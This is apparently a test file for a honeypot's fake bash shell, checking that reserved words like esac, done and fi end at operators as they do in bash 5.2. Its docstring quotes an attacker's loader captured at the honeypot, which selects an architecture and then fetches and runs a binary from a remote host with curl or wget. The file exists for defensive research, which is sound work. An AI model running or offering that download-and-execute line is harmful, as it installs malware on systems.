#!/usr/bin/env python3
"""A reserved word that needed a space on both sides of it.

On 2026-10-04 at 00:07 and again at 11:03, 203.0.113.97 sent the same
loader, which picks its architecture the way nearly all of them do:

    A=$(uname -m);case $A in x86_64)U=x86_64;;i686|i386)U=x86;;\\
    aarch64|arm64)U=arm64;;*)exit 0;;esac;(curl -fsSL \\
    http://203.0.113.96/$U -o .$U||wget -q ...)&&chmod +x .$U&&./.$U

Written tight, the way a one-liner is. Our shell answered

    bash: line 1: case: command not found

because every keyword scanner in fakeshell.py demanded whitespace around
a reserved word. `;;esac` did not close the case, so the whole statement
ran as a command named `case`, `U` was never assigned, and the fetch that
followed asked the dropper for `http://203.0.113.96/` -- the empty path.
The log recorded `process_started ./.$U` with the dollar sign still in
it. Two deliveries, no payload.

bash ends a reserved word at an operator, not at a space. Measured in a
debian:trixie container, bash 5.2.37, all of these run:

    case x in x)echo hit;;esac          esac>/dev/null      done|wc -l
    case x in x)echo hit;esac           esac&&echo after    fi||echo fell
    case x in(x)echo hit;; esac         esac|cat            done 2>&1

and so does a case nested inside an arm, which is how every init script
branches on a subcommand:

    case $1 in start)case $2 in now)go;;esac;;esac

That last one failed in *every* form, spaced or tight, one line or seven,
because the arm splitter had no idea what a nested case was and let the
inner `;;` end the outer arm.

53 forms were measured against trixie. 21 of the 28 case forms and 10 of
the 17 loop/conditional forms disagreed. The one that still does is
`case esac in esac)...`, a syntax error in bash and "kw" here -- this
shell has no syntax errors at all (`if` alone answers "command not
found" where bash reports an unexpected newline), so that belongs to
that gap and not to this one.

Usage:  python3 tests/casewordtest.py
"""

# Allow direct execution from any working directory.
import sys as _suite_sys
from pathlib import Path as _suite_path
_suite_root = _suite_path(__file__).resolve().parent.parent
for _suite_dir in (_suite_root / "data", _suite_root / "lib", _suite_root):
    _suite_sys.path.insert(0, str(_suite_dir))

import os
import sys
import tempfile

TMP = tempfile.mkdtemp(prefix="caseword-")
os.environ["HONEY_LOG_DIR"] = TMP
os.environ["HONEY_DOWNLOAD_DIR"] = os.path.join(TMP, "downloads")

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import fakeshell as fs                                        # noqa: E402

CHECKS, FAILS = [], []


def check(name, got, want, note=""):
    ok = got == want
    CHECKS.append(ok)
    if not ok:
        FAILS.append("FAIL %s\n  got  %r\n  want %r%s"
                     % (name, got, want, "\n  -- " + note if note else ""))


def run(cmd):
    """(combined output with newlines as |, rc) -- never raises."""
    try:
        s = fs.Shell(fs.VFS(), peer="203.0.113.77", user="root")
        s.exec_mode = True
        out = s.run(cmd)
        err = "".join(s._err)
        s._err.clear()
        return ((out or "") + err).replace("\n", "|"), s.last_rc
    except Exception as exc:                      # noqa: BLE001
        return ("EXCEPTION %s: %s" % (type(exc).__name__, exc), "exc")


# ---------------------------------------------------------------------------
# the attacker's own line
# ---------------------------------------------------------------------------
LOADER = ('A=$(uname -m);case $A in x86_64)U=x86_64;;i686|i386)U=x86;;'
          'aarch64|arm64)U=arm64;;armv7l|armv6l)U=arm;;mips)U=mips;;'
          'mipsel)U=mipsel;;*)exit 0;;esac;echo "want http://h/$U -o .$U"')

check("the arch switch 203.0.113.97 sent resolves $U",
      run(LOADER), ("want http://h/x86_64 -o .x86_64|", 0),
      "it answered 'case: command not found' and left $U empty, so the "
      "fetch asked the dropper for the empty path and we kept no payload")

# ---------------------------------------------------------------------------
# the boundary sets, named once rather than spelled out at six scanners
# ---------------------------------------------------------------------------
_after = getattr(fs, "_KW_AFTER", None)
_in = getattr(fs, "_IN_AFTER", None)
_before = getattr(fs, "_KW_BEFORE", None)

check("there is one set for what may follow fi/done/esac",
      isinstance(_after, str), True,
      "six separate scanners each spelled the boundary out, and each one "
      "of them omitted the operators")
check("...and it holds every operator bash ends a word at",
      sorted(set(";)&|<>") - set(_after or "")), [],
      "esac>/dev/null, esac&&cmd, esac|cat and fi||echo all ran as commands")
check("there is a set for what may follow `in` in a case head",
      isinstance(_in, str) and "(" in _in, True,
      "`case x in(x)` -- the optional leading paren -- opened nothing")
check("there is a set for what a keyword may start after",
      isinstance(_before, str) and ")" in _before, True,
      "a nested `a)case b in ...` was not seen as opening a case at all")

# ---------------------------------------------------------------------------
# measured in debian:trixie, bash 5.2.37, 2026-10-04
# ---------------------------------------------------------------------------
TRIXIE = [
    # name,               command,                                 out,   rc
    ("dsemi-esac",        'case x in x)echo hit;;esac',             "hit|", 0),
    ("semi-esac",         'case x in x)echo hit;esac',              "hit|", 0),
    ("nl-esac",           'case x in x)echo hit;;\nesac',           "hit|", 0),
    ("sp-esac",           'case x in x)echo hit;; esac',            "hit|", 0),
    ("tab-esac",          'case x in x)echo hit;;\tesac',           "hit|", 0),
    ("star-only",         'case zzz in *)echo star;;esac',         "star|", 0),
    ("empty-arm",         'case x in x);;esac;echo rc=$?',        "rc=0|", 0),
    ("in-as-word",        'case in in in)echo kw2;;esac',          "kw2|", 0),
    ("esac-dquote",       'echo "esac"',                          "esac|", 0),
    # esac followed by an operator with no space
    ("esac-redir-tight",  'case x in x)echo hit;;esac>/dev/null;echo done',
                                                                 "done|", 0),
    ("esac-redir-mid",    'case x in x)echo hit;; esac>/dev/null;echo done',
                                                                 "done|", 0),
    ("esac-redir-sp",     'case x in x)echo hit;; esac >/dev/null;echo done',
                                                                 "done|", 0),
    ("esac-semi-tight",   'case x in x)echo hit;;esac;echo after',
                                                            "hit|after|", 0),
    ("esac-amp-tight",    'case x in x)echo hit;;esac&&echo after',
                                                            "hit|after|", 0),
    ("esac-pipe-tight",   'case x in x)echo hit;;esac|cat',         "hit|", 0),
    ("esac-or-tight",     'case nomatch in x)echo hit;;esac||echo fell',
                                                                      "", 0),
    ("esac-brace",        '{ case x in x)echo hit;;esac; }',        "hit|", 0),
    # the optional leading paren on a pattern
    ("lparen-arm",        'case x in(x)echo hit;;esac',             "hit|", 0),
    ("lparen-arm-sp",     'case x in ( x ) echo hit;; esac',        "hit|", 0),
    ("lparen-alt",        'case y in(x|y)echo hit;;esac',           "hit|", 0),
    # fallthrough terminators, tight
    ("semiamp-tight",     'case x in x)echo one;&y)echo two;;esac',
                                                              "one|two|", 0),
    ("dsemiamp-tight",    'case x in x)echo one;;&y)echo two;;esac', "one|", 0),
    # case inside other things
    ("subshell-case",     '(case x in x)echo sub;;esac)',           "sub|", 0),
    ("func-case",         'f(){ case $1 in a)echo A;;*)echo other;;esac;};'
                          'f a;f z',                           "A|other|", 0),
    ("dsemi-nl-esac",     'case x in\n  x) echo hit ;;\n  *) echo no ;;\nesac',
                                                                  "hit|", 0),
    # a nested case: broken in every form before this sweep
    ("nest-tight",        'case a in a)case b in b)echo deep;;esac;;esac',
                                                                 "deep|", 0),
    ("nest-spaced",       'case a in a) case b in b) echo deep;; esac;; esac',
                                                                 "deep|", 0),
    ("nest-multiline",    'case a in\n  a)\n    case b in\n      b) echo deep'
                          ' ;;\n    esac\n    ;;\nesac',          "deep|", 0),
    ("nest-3deep",        'case a in a)case b in b)case c in c)echo x3;;'
                          'esac;;esac;;esac',                      "x3|", 0),
    ("nest-sibling",      'case b in a)echo A;;b)case q in q)echo Q;;esac;;'
                          'c)echo C;;esac',                         "Q|", 0),
    ("nest-func",         'f(){ case $1 in start)case $2 in now)echo GO;;'
                          '*)echo LATER;;esac;;stop)echo S;;esac;};'
                          'f start now;f start later;f stop',
                                                          "GO|LATER|S|", 0),
    ("case-in-subst",     'x=$(case a in a)echo sub;;esac);echo [$x]',
                                                                "[sub]|", 0),
    ("case-in-forloop",   'for i in a b;do case $i in a)echo A;;b)echo B;;'
                          'esac;done',                            "A|B|", 0),
    # the same omission on loops and conditionals
    ("done-redir-tight",  'for i in 1 2;do echo $i;done>/dev/null;echo ok',
                                                                   "ok|", 0),
    ("done-amp-tight",    'for i in 1;do echo a;done&&echo after',
                                                              "a|after|", 0),
    ("done-pipe-tight",   'for i in 1 2;do echo $i;done|wc -l',       "2|", 0),
    ("done-or-tight",     'for i in 1;do false;done||echo fell',   "fell|", 0),
    ("done-semi-tight",   'for i in 1;do echo a;done;echo after',
                                                              "a|after|", 0),
    ("fi-redir-tight",    'if true;then echo hit;fi>/dev/null;echo ok',
                                                                   "ok|", 0),
    ("fi-amp-tight",      'if true;then echo hit;fi&&echo after',
                                                            "hit|after|", 0),
    ("fi-pipe-tight",     'if true;then echo hit;fi|cat',           "hit|", 0),
    # an if whose condition fails and has no else still returns 0, so the
    # || must NOT fire -- unlike the loop above, whose rc is its last command
    ("fi-or-tight",       'if false;then echo x;fi||echo fell',        "", 0),
    ("fi-semi-tight",     'if true;then echo hit;fi;echo after',
                                                            "hit|after|", 0),
    ("while-done-tight",  'i=0;while [ $i -lt 2 ];do i=$((i+1));done;echo i=$i',
                                                                  "i=2|", 0),
    ("until-done-tight",  'i=0;until [ $i -ge 2 ];do i=$((i+1));done;echo i=$i',
                                                                  "i=2|", 0),
    ("nested-done-tight", 'for i in 1;do for j in a;do echo $i$j;done;done',
                                                                   "1a|", 0),
    ("esac-done-mix",     'for i in x;do case $i in x)echo m;;esac;done',
                                                                    "m|", 0),
]

_diff = []
for _name, _cmd, _out, _rc in TRIXIE:
    got = run(_cmd)
    if got != (_out, _rc):
        _diff.append((_name, got, (_out, _rc)))
check("every form measured in debian:trixie answers the same here",
      _diff, [],
      "bash 5.2.37 in a debian:trixie container is the reader; %d of %d "
      "forms disagreed before this sweep" % (len(_diff), len(TRIXIE)))

# ---------------------------------------------------------------------------
# dropping the whitespace requirement must not make a word look like one
# ---------------------------------------------------------------------------
check("a word that merely ends in esac does not terminate a case",
      run('case x in x)echo mesac;'),
      ("bash: line 1: case: command not found|", 127),
      "the regex gained a lookbehind for exactly this: without it "
      "`echo mesac;` closed the statement and it printed `echo m`")
check("...nor does one ending in done",
      run('echo undone'), ("undone|", 0))
check("...nor one ending in fi",
      run('echo wifi'), ("wifi|", 0))
check("an unterminated case is still not a case",
      run('case x in x)echo hit'),
      ("bash: line 1: case: command not found|", 127))

for f in FAILS:
    print(" ", f)
print("   caseword: %d checks, %d differ" % (len(CHECKS), len(FAILS)))
sys.exit(1 if FAILS else 0)
